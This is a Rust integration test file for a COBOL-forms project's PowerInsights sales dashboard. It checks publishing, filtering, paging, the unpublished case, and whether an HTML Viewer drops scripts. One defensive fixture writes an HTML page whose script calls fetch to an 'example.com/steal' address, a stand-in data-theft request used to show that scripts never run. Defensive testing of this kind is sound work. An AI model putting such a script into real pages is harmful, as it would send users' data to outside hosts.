// SPDX-License-Identifier: Apache-2.0
// Copyright (c) 2026 Emerson Lopes and PowerRustCOBOL contributors
//
// Licensed under the Apache License, Version 2.0.
// See the LICENSE file in the project root for full license information.

//! Spec 117 T42: the PowerInsights example's `forms/SalesDashboard.cfrm`, run as the developer runs
//! it, with `rcrun run-form --headless` (R10, R19, A20).
//!
//! * **Published:** the example is copied and its insight published (version 1). The dashboard's
//!   Viewer opens it by itself (`onLoaded` writes the version into the status line), the channel
//!   ComboBox filters it (`InsightSetFilter`, then `onInsightFilterChanged` writes the filters
//!   line), the Regions button turns its page and Clear filters takes the filter away.
//! * **Not published:** the example as it ships has no published version: the form's `onError`
//!   writes why into the status line, and nothing else breaks.
//! * **A20:** a Viewer given a `.html` file that holds a script is not taken for an insight: no
//!   insight version, no error, and the host draws it as the HTML subset, which runs no script
//!   (`cobolt-forms` `viewer.rs`, `javascript_is_dropped_and_an_unsupported_layout_degrades_to_its_content`). That only a published `insight:`
//!   source reaches the web view is `cobolt-form-host`'s
//!   `only_a_published_insight_source_gets_a_web_view_and_a_html_file_never_does`.

use std::path::{Path, PathBuf};
use std::process::Command;

use serde_json::{json, Value};

const EXAMPLE: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/../../examples/PowerInsights");
const ID: &str = "sales-performance-2026";
const FORM: &str = "forms/SalesDashboard.cfrm";
const PROGRAM: &str = "generated/SalesDashboard.cbl";

struct Project {
    root: PathBuf,
}

impl Drop for Project {
    fn drop(&mut self) {
        cobolt_insight::version::make_writable(&self.root);
        let _ = std::fs::remove_dir_all(&self.root);
    }
}

fn copy(src: &Path, dst: &Path) {
    std::fs::create_dir_all(dst).unwrap();
    for e in std::fs::read_dir(src).unwrap().flatten() {
        let n = e.file_name().to_string_lossy().into_owned();
        if ["dist", "bin", "debug", "temp", "Knowledge Base", "versions", "state.toml", "generated"].contains(&n.as_str())
            || n.ends_with(".lck")
        {
            // `generated/` is the developer's (and git-ignored): the test makes its own below. The
            // Backend's `backend/generated` is a different folder and is copied.
            if !(n == "generated" && src.ends_with("backend")) {
                continue;
            }
        }
        let to = dst.join(&n);
        if e.path().is_dir() {
            copy(&e.path(), &to);
        } else {
            std::fs::copy(e.path(), to).unwrap();
        }
    }
}

/// The example, copied, with the dashboard's program generated; `publish` publishes its insight.
fn project(tag: &str, publish: bool) -> Project {
    let root = std::env::temp_dir().join(format!("prc-117-t42-{tag}-{}", std::process::id()));
    if root.exists() {
        cobolt_insight::version::make_writable(&root);
        std::fs::remove_dir_all(&root).unwrap();
    }
    copy(Path::new(EXAMPLE), &root);
    let p = Project { root };
    std::fs::create_dir_all(p.root.join("generated")).unwrap();
    let form = cobolt_forms::load_form(&p.root.join(FORM)).unwrap();
    std::fs::write(p.root.join(PROGRAM), cobolt_codegen::generate(&form)).unwrap();
    if publish {
        let root = cobolt_project_tools::ProjectRoot::open(&p.root).unwrap();
        let mut host = cobolt_project_tools::HeadlessHost::new(&p.root, "test");
        let actor = cobolt_insight::state::Actor { who: "developer", when: "2026-12-12T00:00:00Z" };
        cobolt_project_tools::insight::publish(&mut host, &root, ID, &actor, &Default::default()).unwrap();
    }
    p
}

/// Run `form` headless with `steps`; the values read, in order.
fn run(p: &Project, form: &str, program: &str, steps: &Value) -> Vec<String> {
    let script = p.root.join("steps.json");
    std::fs::write(&script, steps.to_string()).unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_rcrun"))
        .args(["run-form", form, program, "--designer", "--headless", script.to_str().unwrap(), "--headless-limit", "60"])
        .current_dir(&p.root)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    assert!(out.status.success(), "rcrun run-form {form} failed:\n{stdout}\n{}", String::from_utf8_lossy(&out.stderr));
    let report: Value = stdout
        .lines()
        .find_map(|l| l.strip_prefix("@RUN-FORM-RESULT "))
        .and_then(|j| serde_json::from_str(j).ok())
        .unwrap_or_else(|| panic!("no result line in:\n{stdout}"));
    report["steps"]
        .as_array()
        .map(|s| s.iter().filter(|st| st.get("read").is_some()).map(|st| st["value"].as_str().unwrap_or("").trim().to_owned()).collect())
        .unwrap_or_default()
}

fn read(control: &str, property: &str) -> Value {
    json!({"read": {"control": control, "property": property}})
}

#[test]
fn the_example_dashboard_shows_filters_and_pages_its_published_insight() {
    let p = project("published", true);
    let steps = json!([
        {"wait_ms": 1500},
        read("LBL-STATUS", "Caption"),
        read("VWR-SALES", "Format"),
        // A pick in the list, as the ComboBox reports one: its value and its index, then the event.
        {"set": {"control": "CMB-CHANNEL", "property": "Value", "value": "Retail"}},
        {"set": {"control": "CMB-CHANNEL", "property": "SelectedIndex", "value": "3"}},
        {"event": {"control": "CMB-CHANNEL", "name": "onSelectedIndexChanged"}},
        {"wait_ms": 500},
        read("VWR-SALES", "InsightFilters"),
        read("LBL-FILTERS", "Caption"),
        {"event": {"control": "BTN-REGIONS", "name": "onClick"}},
        {"wait_ms": 500},
        read("VWR-SALES", "Page"),
        {"event": {"control": "BTN-CLEAR", "name": "onClick"}},
        {"wait_ms": 500},
        read("VWR-SALES", "InsightFilters"),
        read("CMB-CHANNEL", "SelectedIndex"),
    ]);
    let got = run(&p, FORM, PROGRAM, &steps);
    let retail = r#"{"slicers":[{"field":"channel","values":["Retail"]}]}"#;
    let want = [
        "Version 1 is shown. Click a bar, a slice or a month to filter the other visuals.".to_string(),
        "Insight".to_string(),
        retail.to_string(),
        format!("Filters: {retail}"),
        "2".to_string(),
        String::new(),
        "1".to_string(),
    ];
    assert_eq!(got, want, "status, format, the channel filter, the filters line, the Regions page, then cleared");
}

#[test]
fn the_example_dashboard_says_why_when_its_insight_is_not_published() {
    let p = project("unpublished", false);
    let got = run(&p, FORM, PROGRAM, &json!([{"wait_ms": 1500}, read("LBL-STATUS", "Caption"), read("VWR-SALES", "InsightVersion")]));
    assert!(got[0].starts_with(&format!("the insight \"{ID}\" has no live version: publish it")), "the status line says why: {:?}", got[0]);
    assert_eq!(got[1], "", "no version is shown");
}

/// A20: a `.html` file with a script is shown as the HTML subset; no insight, no player.
#[test]
fn a_viewer_on_a_html_file_with_a_script_shows_it_as_html_and_runs_nothing() {
    let p = project("html", false);
    std::fs::create_dir_all(p.root.join("Assets")).unwrap();
    std::fs::write(
        p.root.join("Assets/page-with-script.html"),
        "<html><body><h1>Quarterly note</h1><p>Plain text.</p>\
         <script>document.title = 'ran'; fetch('https://example.com/steal');</script></body></html>",
    )
    .unwrap();
    let mut form = cobolt_forms::load_form(&p.root.join(FORM)).unwrap();
    let vwr = form.controls.iter_mut().find(|c| c.id == "VWR-SALES").unwrap();
    vwr.set_prop("Source", cobolt_forms::PropValue::String("Assets/page-with-script.html".into()));
    let html_form = p.root.join("forms/HtmlNote.cfrm");
    form.name = "HTML-NOTE".into();
    cobolt_forms::save_form(&form, &html_form).unwrap();
    let form = cobolt_forms::load_form(&html_form).unwrap();
    std::fs::write(p.root.join("generated/HtmlNote.cbl"), cobolt_codegen::generate(&form)).unwrap();
    let got = run(
        &p,
        "forms/HtmlNote.cfrm",
        "generated/HtmlNote.cbl",
        &json!([{"wait_ms": 1500}, read("VWR-SALES", "Format"), read("VWR-SALES", "InsightVersion"), read("VWR-SALES", "LastError")]),
    );
    // A designed document is drawn by the host (spec 058), which records no `Format`: what matters
    // here is that nothing took it for an insight. No version, no error, never `Insight`.
    assert_ne!(got[0], "Insight", "a .html file is never an insight");
    assert_eq!(got[1..], ["", ""], "no insight version, no error");
}
